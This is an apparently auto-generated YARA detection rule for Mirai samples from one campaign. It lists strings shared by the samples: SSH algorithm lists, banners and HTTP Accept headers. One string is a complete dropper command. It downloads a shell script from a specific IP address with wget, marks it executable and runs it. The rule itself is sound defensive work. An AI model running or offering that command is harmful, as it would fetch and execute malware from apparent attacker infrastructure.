rule Sightlines_c2_53b93762_mirai
{
    meta:
        author = "Sightlines (automatically generated)"
        description = "Strings shared by the samples of campaign c2-53b93762"
        date = "2026-12-11"
        campaign = "c2-53b93762"
        family = "mirai"
        hash = "146f87232e870edcffb52f0cc57707b556bad10dc25978229af31df581b8d5de"
        reference = "https://sourcediver42.github.io/sightlines/campaigns/c2-53b93762.json"
        license = "Detection Rule License (DRL) 1.1"
    strings:
        $s0 = "cd /tmp; wget http://195.133.9.116/bins/kla.sh -O k 2>/dev/null; chmod +x k 2>/dev/null; ./k" ascii
        $s1 = "curve25519-sha256,curve25519-sha256@libssh.org,ecdh-sha2-nistp256,ecdh-sha2-nistp384,diffie-hellman-" ascii
        $s2 = "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8" ascii
        $s3 = "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8" ascii
        $s4 = "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8" ascii
        $s5 = "chacha20-poly1305@openssh.com,aes128-ctr,aes192-ctr,aes256-ctr,aes128-gcm@openssh.com,aes256-gcm@ope" ascii
        $s6 = "group-exchange-sha256,diffie-hellman-group16-sha512,diffie-hellman-group14-sha256" ascii
        $s7 = "text/html, application/xhtml+xml, application/xml;q=0.9, */*;q=0.8" ascii
        $s8 = "SSH-2.0-OpenSSH_8.4p1 Debian-5+deb11u3" ascii
        $s9 = "umac-64-etm@openssh.com,umac-128-etm@openssh.com,hmac-sha2-256-etm@openssh.com,hmac-sha2-512-etm@ope" ascii
        $s10 = "SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.6" ascii
        $s11 = "ssh-ed25519,ecdsa-sha2-nistp256,ecdsa-sha2-nistp384,rsa-sha2-512,rsa-sha2-256" ascii
    condition:
        uint32(0) == 0x464C457F and filesize < 1048576 and 12 of them
}
